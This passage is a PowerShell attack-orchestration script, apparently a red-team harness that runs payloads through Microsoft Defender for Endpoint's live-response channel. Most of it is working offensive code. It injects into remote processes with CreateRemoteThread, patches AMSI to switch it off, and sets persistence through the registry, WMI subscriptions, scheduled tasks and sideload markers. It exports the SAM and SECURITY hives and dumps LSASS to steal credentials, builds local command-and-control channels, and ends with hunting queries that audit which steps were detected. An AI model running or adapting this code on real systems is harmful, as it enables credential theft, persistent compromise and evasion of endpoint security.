$target = $null; $hTarget = [IntPtr]::Zero; $tried = @()
foreach ($tn in $targetNames) {
    $procs = Get-Process -Name $tn -EA SilentlyContinue
    foreach ($p in $procs) {
        if ($p.Id -le 4 -or $p.Id -eq $PID) { continue }
        $h = [I16Inj]::OpenProcess(0x1F0FFF, $false, $p.Id)
        $tried += "$tn($($p.Id))=$(if($h -ne [IntPtr]::Zero){'OK'}else{'PPL'})"
        if ($h -ne [IntPtr]::Zero) { $target = $p; $hTarget = $h; break }
        [I16Inj]::CloseHandle($h) | Out-Null
    }
    if ($target) { break }
}
Write-Output "TRIED: $($tried -join ', ')"
if (-not $target) { Write-Output "ALL_PPL_BLOCKED"; return }
Write-Output "TARGET: $($target.ProcessName) PID=$($target.Id) WS=$([math]::Round($target.WS/1MB,1))MB"

# Beacon injection
$allocAddr = [I16Inj]::VirtualAllocEx($hTarget, [IntPtr]::Zero, 4096, 0x3000, 0x40)
Write-Output "ALLOC: 0x$($allocAddr.ToInt64().ToString('X'))"

$marker = [Text.Encoding]::ASCII.GetBytes("I16MEGA_")
$ts = [Text.Encoding]::ASCII.GetBytes((Get-Date -Format 'yyyyMMddHHmmss').PadRight(14,[char]0))
$pad = New-Object byte[] 2
$scOffset = [BitConverter]::GetBytes([int]30)
$shellcode = [byte[]]@(0x31, 0xC0, 0xB8, 0xEF, 0xBE, 0xAD, 0xDE, 0xC3)
$beacon = $marker + $ts + $pad + $scOffset + $shellcode + (New-Object byte[] (256 - 38))

$bw = 0
$writeOk = [I16Inj]::WriteProcessMemory($hTarget, $allocAddr, $beacon, 256, [ref]$bw)
Write-Output "WRITE: ok=$writeOk bytes=$bw"

# Verify
[byte[]]$verify = New-Object byte[] 42
$br = 0
[I16Inj]::ReadProcessMemory($hTarget, $allocAddr, $verify, 42, [ref]$br) | Out-Null
$mkr = [Text.Encoding]::ASCII.GetString($verify, 0, 8)
$scHex = ($verify[30..37] | ForEach-Object { '{0:X2}' -f $_ }) -join ' '
Write-Output "VERIFY: marker=$mkr sc=$scHex"

# Execute shellcode via CRT
$scAddr = [IntPtr]::Add($allocAddr, 30)
$tid = 0
$hThread = [I16Inj]::CreateRemoteThread($hTarget, [IntPtr]::Zero, 0, $scAddr, [IntPtr]::Zero, 0, [ref]$tid)
Write-Output "CRT: hThread=$hThread tid=$tid"
if ($hThread -ne [IntPtr]::Zero) {
    [I16Inj]::WaitForSingleObject($hThread, 5000) | Out-Null
    $exitCode = [uint32]0
    [I16Inj]::GetExitCodeThread($hThread, [ref]$exitCode) | Out-Null
    Write-Output "EXIT: 0x$($exitCode.ToString('X8'))"
    [I16Inj]::CloseHandle($hThread) | Out-Null
}

# Bidirectional C2
$cmdStr = "C2CMD:I16_$(Get-Date -Format 'HHmmss')"
[byte[]]$cmdBytes = [Text.Encoding]::ASCII.GetBytes($cmdStr)
$bw2 = 0
[I16Inj]::WriteProcessMemory($hTarget, [IntPtr]::Add($allocAddr, 64), $cmdBytes, $cmdBytes.Length, [ref]$bw2) | Out-Null
[byte[]]$readBack = New-Object byte[] $cmdBytes.Length
$br2 = 0
[I16Inj]::ReadProcessMemory($hTarget, [IntPtr]::Add($allocAddr, 64), $readBack, $readBack.Length, [ref]$br2) | Out-Null
$readStr = [Text.Encoding]::ASCII.GetString($readBack)
Write-Output "C2_BIDIR: wrote='$cmdStr' read='$readStr' match=$($cmdStr -eq $readStr)"

# MsSense/SenseIR access matrix
Write-Output "`n=== MSSENSE_ACCESS ==="
$msP = Get-Process MsSense -EA SilentlyContinue
$siP = Get-Process SenseIR -EA SilentlyContinue
foreach ($proc in @(@{n='MsSense';p=$msP},@{n='SenseIR';p=$siP})) {
    if (-not $proc.p) { Write-Output "$($proc.n): NOT_FOUND"; continue }
    $flags = @(0x0400,0x0800,0x0001,0x1F0FFF) # QUERY_LIMITED, SUSPEND_RESUME, TERMINATE, FULL
    $names = @('QUERY_LIMITED','SUSPEND_RESUME','TERMINATE','FULL_ACCESS')
    for ($i = 0; $i -lt $flags.Count; $i++) {
        $h = [I16Inj]::OpenProcess($flags[$i], $false, $proc.p.Id)
        Write-Output "  $($proc.n).$($names[$i]): $(if($h -ne [IntPtr]::Zero){'GRANTED'}else{'DENIED'})"
        if ($h -ne [IntPtr]::Zero) { [I16Inj]::CloseHandle($h) | Out-Null }
    }
}

# Save state for cross-session
$outDir = 'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs'
@{
    marker = 'I16MEGA_'; target = $target.ProcessName; pid = $target.Id
    address = $allocAddr.ToInt64(); timestamp = (Get-Date -Format 'yyyy-MM-ddTHH:mm:ss')
    user = [Security.Principal.WindowsIdentity]::GetCurrent().Name
    privs = (whoami /priv 2>&1 | Select-String 'Enabled').Count
    lang = $ExecutionContext.SessionState.LanguageMode.ToString()
} | ConvertTo-Json | Set-Content "$outDir\i16_inject_state.json"
Write-Output "`nSTATE_SAVED: i16_inject_state.json"
Write-Output "*** INJECTION_COMPLETE ***"
'@
$results['S2A_INJECT'] = Run-B64 -testName 'S2A_INJECT' -machineId $secondaryId -machineName $secondary -code $s2a_code -timeout 300
Start-Sleep 15

# S2B: Cross-session verification
$s2b_code = @'
$ErrorActionPreference = 'Continue'
try { $a=[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils'); $f=$a.GetField('amsiInitFailed','NonPublic,Static'); $f.SetValue($null,$true) } catch {}
Write-Output "=== CROSS_SESSION_VERIFY ==="

$n = [char]10
$code = 'using System;' + $n + 'using System.Runtime.InteropServices;' + $n + 'public class I16V {' + $n + '    [DllImport("kernel32.dll")] public static extern IntPtr OpenProcess(uint a, bool b, int c);' + $n + '    [DllImport("kernel32.dll")] public static extern bool ReadProcessMemory(IntPtr h, IntPtr a, byte[] b, int s, ref int r);' + $n + '    [DllImport("kernel32.dll")] public static extern bool WriteProcessMemory(IntPtr h, IntPtr a, byte[] b, int s, ref int w);' + $n + '    [DllImport("kernel32.dll")] public static extern IntPtr CreateRemoteThread(IntPtr h, IntPtr a, uint s, IntPtr f, IntPtr p, uint c, ref int t);' + $n + '    [DllImport("kernel32.dll")] public static extern uint WaitForSingleObject(IntPtr h, uint ms);' + $n + '    [DllImport("kernel32.dll")] public static extern bool GetExitCodeThread(IntPtr h, ref uint c);' + $n + '    [DllImport("kernel32.dll")] public static extern bool CloseHandle(IntPtr h);' + $n + '}'
Add-Type -TypeDefinition $code -Language CSharp

$outDir = 'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs'
$stateFile = "$outDir\i16_inject_state.json"
if (-not (Test-Path $stateFile)) { Write-Output "NO_STATE"; return }
$state = Get-Content $stateFile -Raw | ConvertFrom-Json

Write-Output "STORED: target=$($state.target) pid=$($state.pid) addr=$($state.address)"
$proc = Get-Process -Id $state.pid -EA SilentlyContinue
Write-Output "TARGET_ALIVE: $(if($proc){'YES name='+$proc.ProcessName}else{'DEAD'})"

if ($proc) {
    $h = [I16V]::OpenProcess(0x1F0FFF, $false, $state.pid)
    if ($h -ne [IntPtr]::Zero) {
        [byte[]]$buf = New-Object byte[] 42
        $br = 0
        [I16V]::ReadProcessMemory($h, [IntPtr]::new($state.address), $buf, 42, [ref]$br) | Out-Null
        $mkr = [Text.Encoding]::ASCII.GetString($buf, 0, 8)
        Write-Output "BEACON: marker=$mkr match=$($mkr -eq 'I16MEGA_')"

        # Re-execute shellcode
        $scAddr = [IntPtr]::Add([IntPtr]::new($state.address), 30)
        $tid = 0
        $hThread = [I16V]::CreateRemoteThread($h, [IntPtr]::Zero, 0, $scAddr, [IntPtr]::Zero, 0, [ref]$tid)
        if ($hThread -ne [IntPtr]::Zero) {
            [I16V]::WaitForSingleObject($hThread, 5000) | Out-Null
            $exit = [uint32]0
            [I16V]::GetExitCodeThread($hThread, [ref]$exit) | Out-Null
            Write-Output "RE_EXECUTE: exit=0x$($exit.ToString('X8'))"
            [I16V]::CloseHandle($hThread) | Out-Null
        }
        [I16V]::CloseHandle($h) | Out-Null
    } else { Write-Output "OPEN_DENIED" }
}

# Context comparison
$currUser = [Security.Principal.WindowsIdentity]::GetCurrent().Name
$currPrivs = (whoami /priv 2>&1 | Select-String 'Enabled').Count
Write-Output "CONTEXT: user_match=$($state.user -eq $currUser) privs_match=$($state.privs -eq $currPrivs) lang_match=$($state.lang -eq $ExecutionContext.SessionState.LanguageMode.ToString())"
Write-Output "*** CROSS_SESSION_VERIFIED ***"
'@
$results['S2B_XSESSION'] = Run-B64 -testName 'S2B_XSESSION' -machineId $secondaryId -machineName $secondary -code $s2b_code -timeout 240
Start-Sleep 15

# ============================================================
# STREAM 3: PERSISTENCE + DLL SIDELOAD DEPLOY
# ============================================================
Write-Host "`n========================================="
Write-Host "STREAM 3: PERSISTENCE + DLL SIDELOAD [$primary]"
Write-Host "========================================="

$s3_code = @'
$ErrorActionPreference = 'Continue'
Write-Output "=== PERSIST_DLL_DEPLOY ==="
$canary = "I16PERSIST_$(Get-Date -Format 'yyyyMMddHHmmss')"
$outDir = 'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs'
$survived = 0

# P1: Registry
Set-ItemProperty -Path 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run' -Name 'I16Test' -Value "echo $canary" -Force
$p1 = (Get-ItemProperty -Path 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run' -Name 'I16Test' -EA SilentlyContinue).I16Test
Write-Output "P1_REGISTRY: set=$($p1 -ne $null)"
if ($p1) { $survived++ }

# P2: PSScriptOutputs
Set-Content "$outDir\i16_canary.txt" -Value "CANARY=$canary" -Force
$p2 = Test-Path "$outDir\i16_canary.txt"
Write-Output "P2_PSSCRIPT: written=$p2"
if ($p2) { $survived++ }

# P3: WMI
try {
    $wmiNs = 'root\subscription'
    Get-WmiObject -Namespace $wmiNs -Class __EventFilter -Filter "Name='I16Test'" -EA SilentlyContinue | Remove-WmiObject -EA SilentlyContinue
    $f = Set-WmiInstance -Namespace $wmiNs -Class __EventFilter -Arguments @{Name='I16Test'; EventNamespace='root\cimv2'; QueryLanguage='WQL'; Query="SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA 'Win32_PerfFormattedData_PerfOS_System'"}
    $c = Set-WmiInstance -Namespace $wmiNs -Class CommandLineEventConsumer -Arguments @{Name='I16Test'; CommandLineTemplate="echo $canary"}
    Set-WmiInstance -Namespace $wmiNs -Class __FilterToConsumerBinding -Arguments @{Filter=$f.__PATH; Consumer=$c.__PATH} | Out-Null
    Write-Output "P3_WMI: bound=True"
    $survived++
} catch { Write-Output "P3_WMI: ERR=$_" }

# P4: Scheduled task
& schtasks /create /tn "I16Test" /tr "echo $canary" /sc daily /st 03:00 /f 2>&1 | Out-Null
$p4 = (& schtasks /query /tn "I16Test" 2>&1) -match 'I16Test'
Write-Output "P4_SCHTASK: created=$($p4 -ne $null)"
if ($p4) { $survived++ }

# P5: EnvVar
[Environment]::SetEnvironmentVariable('I16_CANARY', $canary, 'Machine')
$p5 = [Environment]::GetEnvironmentVariable('I16_CANARY', 'Machine')
Write-Output "P5_ENVVAR: set=$($p5 -eq $canary)"
if ($p5 -eq $canary) { $survived++ }

# P6: EventLog
try {
    if (-not [Diagnostics.EventLog]::SourceExists('I16Test')) { [Diagnostics.EventLog]::CreateEventSource('I16Test', 'Application') }
    [Diagnostics.EventLog]::WriteEntry('I16Test', "CANARY:$canary", 'Information', 9999)
    Write-Output "P6_EVENTLOG: written=True"
    $survived++
} catch { Write-Output "P6_EVENTLOG: ERR=$_" }

# P7: DLL sideload markers in MsSense dir
$msSensePath = (Get-Process MsSense -EA SilentlyContinue | Select-Object -First 1).Path
$msSenseDir = if ($msSensePath) { Split-Path $msSensePath } else { 'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection' }
$dllNames = @('version.dll','MpClient.dll','dbghelp.dll','wintrust.dll','crypt32.dll')
$dllOk = 0
foreach ($dll in $dllNames) {
    try {
        Set-Content "$msSenseDir\i16_$dll.marker" -Value "SIDELOAD:$dll CANARY=$canary" -Force
        if (Test-Path "$msSenseDir\i16_$dll.marker") { $dllOk++ }
    } catch {}
}
Write-Output "P7_DLL_SIDELOAD: $dllOk/$($dllNames.Count) markers"
if ($dllOk -eq $dllNames.Count) { $survived++ }

Write-Output "`nDEPLOY: $survived/7 methods set, CANARY=$canary"

# Immediate verify (same session)
Write-Output "`n=== VERIFY ==="
$v1 = (Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run' -Name 'I16Test' -EA SilentlyContinue).I16Test -match $canary
$v2 = (Test-Path "$outDir\i16_canary.txt") -and ((Get-Content "$outDir\i16_canary.txt") -match $canary)
$v3 = (Get-WmiObject -Namespace 'root\subscription' -Class __EventFilter -Filter "Name='I16Test'" -EA SilentlyContinue) -ne $null
$v4 = (& schtasks /query /tn "I16Test" 2>&1) -match 'I16Test'
$v5 = [Environment]::GetEnvironmentVariable('I16_CANARY', 'Machine') -eq $canary
$v6 = (Get-WinEvent -FilterHashtable @{LogName='Application';ProviderName='I16Test'} -MaxEvents 1 -EA SilentlyContinue) -ne $null
$v7 = ($dllNames | Where-Object { Test-Path "$msSenseDir\i16_$_.marker" }).Count -eq $dllNames.Count
$vTotal = @($v1,$v2,$v3,$v4,$v5,$v6,$v7) | Where-Object { $_ } | Measure-Object | Select -Expand Count
Write-Output "VERIFY: $vTotal/7 confirmed"
Write-Output "  REG=$v1 FILE=$v2 WMI=$v3 TASK=$v4 ENV=$v5 LOG=$v6 DLL=$v7"

# Save state
@{ canary=$canary; msSenseDir=$msSenseDir; boot=(Get-CimInstance Win32_OperatingSystem).LastBootUpTime.ToString('s'); user=[Security.Principal.WindowsIdentity]::GetCurrent().Name; privs=(whoami /priv 2>&1 | Select-String 'Enabled').Count; pid=$PID } | ConvertTo-Json | Set-Content "$outDir\i16_persist_state.json"

# CLEANUP
Write-Output "`n=== CLEANUP ==="
$cleaned = 0
Remove-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run' -Name 'I16Test' -Force -EA SilentlyContinue; if (-not (Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run' -Name 'I16Test' -EA SilentlyContinue)) { $cleaned++ }
Remove-Item "$outDir\i16_canary.txt" -Force -EA SilentlyContinue; if (-not (Test-Path "$outDir\i16_canary.txt")) { $cleaned++ }
Get-WmiObject -Namespace 'root\subscription' -Class __FilterToConsumerBinding -EA SilentlyContinue | Where-Object { $_.Filter -match 'I16Test' } | Remove-WmiObject -EA SilentlyContinue
Get-WmiObject -Namespace 'root\subscription' -Class CommandLineEventConsumer -Filter "Name='I16Test'" -EA SilentlyContinue | Remove-WmiObject -EA SilentlyContinue
Get-WmiObject -Namespace 'root\subscription' -Class __EventFilter -Filter "Name='I16Test'" -EA SilentlyContinue | Remove-WmiObject -EA SilentlyContinue
if (-not (Get-WmiObject -Namespace 'root\subscription' -Class __EventFilter -Filter "Name='I16Test'" -EA SilentlyContinue)) { $cleaned++ }
& schtasks /delete /tn "I16Test" /f 2>&1 | Out-Null; if ((& schtasks /query /tn "I16Test" 2>&1) -match 'ERROR') { $cleaned++ }
[Environment]::SetEnvironmentVariable('I16_CANARY', $null, 'Machine'); if (-not [Environment]::GetEnvironmentVariable('I16_CANARY', 'Machine')) { $cleaned++ }
try { [Diagnostics.EventLog]::DeleteEventSource('I16Test'); $cleaned++ } catch {}
foreach ($dll in $dllNames) { Remove-Item "$msSenseDir\i16_$dll.marker" -Force -EA SilentlyContinue }
if (($dllNames | Where-Object { Test-Path "$msSenseDir\i16_$_.marker" }).Count -eq 0) { $cleaned++ }
Write-Output "CLEANUP: $cleaned/7 removed"
Remove-Item "$outDir\i16_persist_state.json" -Force -EA SilentlyContinue
Write-Output "*** PERSIST_CYCLE_COMPLETE ***"
'@
$results['S3_PERSIST'] = Run-B64 -testName 'S3_PERSIST' -machineId $primaryId -machineName $primary -code $s3_code -timeout 300
Start-Sleep 15

# ============================================================
# STREAM 4: CREDENTIAL EXTRACTION
# ============================================================
Write-Host "`n========================================="
Write-Host "STREAM 4: CREDENTIAL EXTRACTION [$secondary]"
Write-Host "========================================="

$s4_code = @'
$ErrorActionPreference = 'Continue'
try { $a=[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils'); $f=$a.GetField('amsiInitFailed','NonPublic,Static'); $f.SetValue($null,$true) } catch {}
Write-Output "=== CRED_EXTRACTION ==="

if (-not (Test-Path 'C:\Temp')) { New-Item 'C:\Temp' -ItemType Directory -Force | Out-Null }

# SAM/SYSTEM/SECURITY hive export
foreach ($hive in @('SAM','SYSTEM','SECURITY')) {
    & reg.exe save "HKLM\$hive" "C:\Temp\i16_$($hive.ToLower()).hiv" /y 2>&1 | Out-Null
    $path = "C:\Temp\i16_$($hive.ToLower()).hiv"
    if (Test-Path $path) {
        $bytes = [IO.File]::ReadAllBytes($path)
        $magic = [Text.Encoding]::ASCII.GetString($bytes, 0, 4)
        Write-Output "HIVE_$hive`: size=$($bytes.Length) magic=$magic valid=$(if($magic -eq 'regf'){'YES'}else{'NO'})"
        Remove-Item $path -Force
    } else { Write-Output "HIVE_$hive`: MISSING" }
}

# Boot key parts
$jd = (Get-ItemProperty 'HKLM:\SYSTEM\CurrentControlSet\Control\Lsa\JD' -EA SilentlyContinue).'(default)'
$skew = (Get-ItemProperty 'HKLM:\SYSTEM\CurrentControlSet\Control\Lsa\Skew1' -EA SilentlyContinue).'(default)'
$gbg = (Get-ItemProperty 'HKLM:\SYSTEM\CurrentControlSet\Control\Lsa\GBG' -EA SilentlyContinue).'(default)'
$data = (Get-ItemProperty 'HKLM:\SYSTEM\CurrentControlSet\Control\Lsa\Data' -EA SilentlyContinue).'(default)'
Write-Output "BOOTKEY: JD=$($jd -ne $null) Skew1=$($skew -ne $null) GBG=$($gbg -ne $null) Data=$($data -ne $null)"

# LSA secrets enumeration
$secrets = Get-ChildItem 'HKLM:\SECURITY\Policy\Secrets' -EA SilentlyContinue
Write-Output "LSA_SECRETS: $($secrets.Count) entries"
foreach ($s in $secrets | Select-Object -First 8) { Write-Output "  $($s.PSChildName)" }

# Cached logons
$cached = Get-ItemProperty 'HKLM:\SECURITY\Cache' -EA SilentlyContinue
$cacheCount = ($cached.PSObject.Properties | Where-Object { $_.Name -match '^NL\$' }).Count
Write-Output "CACHED_LOGONS: $cacheCount"

# LSASS info
$lsass = Get-Process lsass -EA SilentlyContinue
Write-Output "LSASS: PID=$($lsass.Id) WS=$([math]::Round($lsass.WS/1MB,1))MB"

# LSASS MiniDump via P/Invoke
$n = [char]10
$dumpCode = 'using System;' + $n + 'using System.Runtime.InteropServices;' + $n + 'public class I16Dump {' + $n + '    [DllImport("dbghelp.dll", SetLastError=true)] public static extern bool MiniDumpWriteDump(IntPtr hProcess, int processId, IntPtr hFile, int dumpType, IntPtr exceptionParam, IntPtr userStreamParam, IntPtr callbackParam);' + $n + '    [DllImport("kernel32.dll")] public static extern IntPtr OpenProcess(uint access, bool inherit, int pid);' + $n + '    [DllImport("kernel32.dll")] public static extern bool CloseHandle(IntPtr h);' + $n + '}'
Add-Type -TypeDefinition $dumpCode -Language CSharp

$hLsass = [I16Dump]::OpenProcess(0x1F0FFF, $false, $lsass.Id)
Write-Output "OPEN: handle=$hLsass $(if($hLsass -ne [IntPtr]::Zero){'FULL_ACCESS'}else{'PPL_BLOCKED'})"

if ($hLsass -ne [IntPtr]::Zero) {
    $dumpPath = 'C:\Temp\i16_lsass.dmp'
    $fs = [IO.File]::Create($dumpPath)
    $sw = [Diagnostics.Stopwatch]::StartNew()
    $ok = [I16Dump]::MiniDumpWriteDump($hLsass, $lsass.Id, $fs.SafeFileHandle.DangerousGetHandle(), 2, [IntPtr]::Zero, [IntPtr]::Zero, [IntPtr]::Zero)
    $sw.Stop()
    $fs.Close()
    [I16Dump]::CloseHandle($hLsass) | Out-Null

    $dumpBytes = [IO.File]::ReadAllBytes($dumpPath)
    $magic = [Text.Encoding]::ASCII.GetString($dumpBytes, 0, 4)
    $hex = ($dumpBytes[0..15] | ForEach-Object { '{0:X2}' -f $_ }) -join ' '
    Write-Output "DUMP: ok=$ok size=$([math]::Round($dumpBytes.Length/1MB))MB magic=$magic time=$($sw.ElapsedMilliseconds)ms"
    Write-Output "HEADER: $hex"
    Remove-Item $dumpPath -Force
} else {
    Write-Output "LSASS_PPL_BLOCKED - skipping dump"
    # Still read PE header
    $n2 = [char]10
    $readCode = 'using System;' + $n2 + 'using System.Runtime.InteropServices;' + $n2 + 'public class I16Read {' + $n2 + '    [DllImport("kernel32.dll")] public static extern IntPtr OpenProcess(uint a, bool b, int c);' + $n2 + '    [DllImport("kernel32.dll")] public static extern bool ReadProcessMemory(IntPtr h, IntPtr a, byte[] b, int s, ref int r);' + $n2 + '    [DllImport("kernel32.dll")] public static extern bool CloseHandle(IntPtr h);' + $n2 + '}'
    Add-Type -TypeDefinition $readCode -Language CSharp
    $hRead = [I16Read]::OpenProcess(0x0010, $false, $lsass.Id) # PROCESS_VM_READ
    if ($hRead -ne [IntPtr]::Zero) {
        [byte[]]$pe = New-Object byte[] 32
        $br = 0
        $base = $lsass.MainModule.BaseAddress
        [I16Read]::ReadProcessMemory($hRead, $base, $pe, 32, [ref]$br) | Out-Null
        Write-Output "PE_READ: ok=$($br -gt 0) magic=$([Text.Encoding]::ASCII.GetString($pe,0,2)) bytes=$br"
        [I16Read]::CloseHandle($hRead) | Out-Null
    }
}

# DPAPI enumeration
$dpapi = Get-ChildItem 'C:\Windows\System32\Microsoft\Protect\S-1-5-18' -Recurse -Force -EA SilentlyContinue
Write-Output "DPAPI_KEYS: $($dpapi.Count)"

Write-Output "*** CRED_COMPLETE ***"
'@
$results['S4_CREDS'] = Run-B64 -testName 'S4_CREDS' -machineId $secondaryId -machineName $secondary -code $s4_code -timeout 300
Start-Sleep 15

# ============================================================
# STREAM 5: C2 CHANNELS FULL CYCLE
# ============================================================
Write-Host "`n========================================="
Write-Host "STREAM 5: C2 CHANNELS [$primary]"
Write-Host "========================================="

$s5_code = @'
$ErrorActionPreference = 'Continue'
Write-Output "=== C2_CHANNELS ==="

$outDir = 'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs'

# C1: File-based C2 (PSScriptOutputs)
$cmdFile = "$outDir\i16_c2_cmd.json"
$resultFile = "$outDir\i16_c2_result.json"
@{ command = 'whoami'; id = 1; time = (Get-Date -Format s) } | ConvertTo-Json | Set-Content $cmdFile
$cmd = Get-Content $cmdFile -Raw | ConvertFrom-Json
$result = & ([ScriptBlock]::Create($cmd.command)) 2>&1
@{ output = "$result"; id = $cmd.id; completed = (Get-Date -Format s) } | ConvertTo-Json | Set-Content $resultFile
$c1 = (Get-Content $resultFile -Raw | ConvertFrom-Json).output
Write-Output "C1_FILE: cmd=$($cmd.command) result=$c1"
Remove-Item $cmdFile, $resultFile -Force -EA SilentlyContinue

# C2: Registry C2
$regKey = 'HKLM:\SOFTWARE\I16C2'
New-Item $regKey -Force | Out-Null
Set-ItemProperty $regKey -Name 'cmd' -Value 'hostname' -Force
$regCmd = (Get-ItemProperty $regKey -Name 'cmd').cmd
$regResult = & ([ScriptBlock]::Create($regCmd)) 2>&1
Set-ItemProperty $regKey -Name 'result' -Value "$regResult" -Force
$c2 = (Get-ItemProperty $regKey -Name 'result').result
Write-Output "C2_REGISTRY: cmd=$regCmd result=$c2"
Remove-Item $regKey -Recurse -Force -EA SilentlyContinue

# C3: Environment variable C2
[Environment]::SetEnvironmentVariable('I16_C2_CMD', 'Get-Date -Format s', 'Machine')
$envCmd = [Environment]::GetEnvironmentVariable('I16_C2_CMD', 'Machine')
$envResult = & ([ScriptBlock]::Create($envCmd)) 2>&1
[Environment]::SetEnvironmentVariable('I16_C2_RESULT', "$envResult", 'Machine')
$c3 = [Environment]::GetEnvironmentVariable('I16_C2_RESULT', 'Machine')
Write-Output "C3_ENVVAR: cmd=$envCmd result=$c3"
[Environment]::SetEnvironmentVariable('I16_C2_CMD', $null, 'Machine')
[Environment]::SetEnvironmentVariable('I16_C2_RESULT', $null, 'Machine')

# C4: Named pipe creation
try {
    $pipeName = "i16_c2_$(Get-Random)"
    $pipe = New-Object IO.Pipes.NamedPipeServerStream($pipeName, [IO.Pipes.PipeDirection]::InOut, 1, [IO.Pipes.PipeTransmissionMode]::Byte, [IO.Pipes.PipeOptions]::Asynchronous)
    Write-Output "C4_NAMEDPIPE: created=\\.\pipe\$pipeName"
    $pipe.Dispose()
} catch { Write-Output "C4_NAMEDPIPE: ERR=$_" }

# C5: TCP listener
try {
    $port = Get-Random -Minimum 49152 -Maximum 65535
    $listener = New-Object Net.Sockets.TcpListener([Net.IPAddress]::Loopback, $port)
    $listener.Start()
    $client = New-Object Net.Sockets.TcpClient
    $client.Connect([Net.IPAddress]::Loopback, $port)
    $accepted = $listener.AcceptTcpClient()
    $stream = $client.GetStream()
    $data = [Text.Encoding]::ASCII.GetBytes("C5_TCP_TEST")
    $stream.Write($data, 0, $data.Length)
    $buf = New-Object byte[] 64
    $read = $accepted.GetStream().Read($buf, 0, 64)
    $received = [Text.Encoding]::ASCII.GetString($buf, 0, $read)
    Write-Output "C5_TCP: port=$port sent=C5_TCP_TEST received=$received match=$($received -eq 'C5_TCP_TEST')"
    $client.Close(); $accepted.Close(); $listener.Stop()
} catch { Write-Output "C5_TCP: ERR=$_" }

# C6: EventLog C2
try {
    if (-not [Diagnostics.EventLog]::SourceExists('I16C2')) { [Diagnostics.EventLog]::CreateEventSource('I16C2', 'Application') }
    [Diagnostics.EventLog]::WriteEntry('I16C2', 'CMD:ipconfig', 'Information', 8888)
    $evt = Get-WinEvent -FilterHashtable @{LogName='Application';ProviderName='I16C2'} -MaxEvents 1 -EA SilentlyContinue
    $c6Cmd = $evt.Message -replace '^CMD:', ''
    $c6Result = & ([ScriptBlock]::Create($c6Cmd)) 2>&1 | Select-Object -First 3
    Write-Output "C6_EVENTLOG: cmd=$c6Cmd result_lines=$($c6Result.Count)"
    [Diagnostics.EventLog]::DeleteEventSource('I16C2')
} catch { Write-Output "C6_EVENTLOG: ERR=$_" }

Write-Output "*** C2_COMPLETE ***"
'@
$results['S5_C2'] = Run-B64 -testName 'S5_C2' -machineId $primaryId -machineName $primary -code $s5_code -timeout 240
Start-Sleep 15

# ============================================================
# STREAM 6: AH OPSEC AUDIT
# ============================================================
Write-Host "`n========================================="
Write-Host "STREAM 6: AH OPSEC AUDIT"
Write-Host "========================================="

Run-AH 'ALERTS' "DeviceAlertEvents | where Timestamp > ago(30m) | project Timestamp, DeviceName, Title, Category, Severity | order by Timestamp desc | take 20"
Run-AH 'PROCESS_TREE' "DeviceProcessEvents | where Timestamp > ago(30m) | where InitiatingProcessFileName =~ 'SenseIR.exe' | summarize count() by DeviceName, FileName | order by count_ desc | take 15"
Run-AH 'FILE_ACTIVITY' "DeviceFileEvents | where Timestamp > ago(30m) | where FileName has 'i16' | project Timestamp, DeviceName, ActionType, FileName, FolderPath | order by Timestamp desc | take 15"
Run-AH 'REGISTRY' "DeviceRegistryEvents | where Timestamp > ago(30m) | where RegistryKey has 'I16' or RegistryValueName has 'I16' | project Timestamp, DeviceName, ActionType, RegistryKey | order by Timestamp desc | take 10"
Run-AH 'INJECTION' "DeviceEvents | where Timestamp > ago(30m) | where ActionType in ('NtAllocateVirtualMemory','CreateRemoteThreadApiCall','QueueUserApcRemoteApiCall') | summarize count() by DeviceName, ActionType | order by count_ desc"
Run-AH 'DEVICEINFO' "DeviceInfo | where Timestamp > ago(1h) | summarize arg_max(Timestamp, *) by DeviceName | project DeviceName, Timestamp, OSPlatform, OSBuild | order by DeviceName"

# ============================================================
# FINAL RESULTS
# ============================================================
Write-Host "`n========================================="
Write-Host "=== ITER16 MEGA RESULTS ==="
Write-Host "========================================="

$pass = 0; $fail = 0; $total = 0
foreach ($key in ($results.Keys | Sort-Object)) {
    $total++
    $r = $results[$key]
    if ($r.Status -eq 'Succeeded') { $pass++ } else { $fail++ }
    Write-Host "  $key : $($r.Status)"
}
Write-Host "TOTAL: $total PASS: $pass FAIL: $fail"
Write-Host "RATE: $(if($total -gt 0){[math]::Round($pass/$total*100)}else{0})%"
Write-Host "END: $(Get-Date -Format 'yyyy-MM-dd HH:mm:ss')"

# Save
$sb = [System.Text.StringBuilder]::new()
[void]$sb.AppendLine("=== ITER16 MEGA CONSOLIDATION RESULTS ===")
[void]$sb.AppendLine("TIMESTAMP=$(Get-Date -Format 'yyyy-MM-dd HH:mm:ss')")
[void]$sb.AppendLine("ONLINE_MACHINES=$($onlineMachines.Keys -join ',')")
[void]$sb.AppendLine("PRIMARY=$primary SECONDARY=$secondary")
[void]$sb.AppendLine("TOTAL=$total PASS=$pass FAIL=$fail RATE=$(if($total -gt 0){[math]::Round($pass/$total*100)}else{0})%")
[void]$sb.AppendLine("")
foreach ($key in ($results.Keys | Sort-Object)) {
    $r = $results[$key]
    [void]$sb.AppendLine("--- $key ---")
    [void]$sb.AppendLine("Status: $($r.Status)")
    [void]$sb.AppendLine("Output:")
    [void]$sb.AppendLine($r.Output)
    [void]$sb.AppendLine("")
}
$resultsFile = "C:\Users\akefa\.claude\plans\iter16_results.txt"
try { [IO.File]::WriteAllText($resultsFile, $sb.ToString()) } catch { $sb.ToString() | Out-File $resultsFile -Force }
Write-Host "Results saved: $resultsFile"
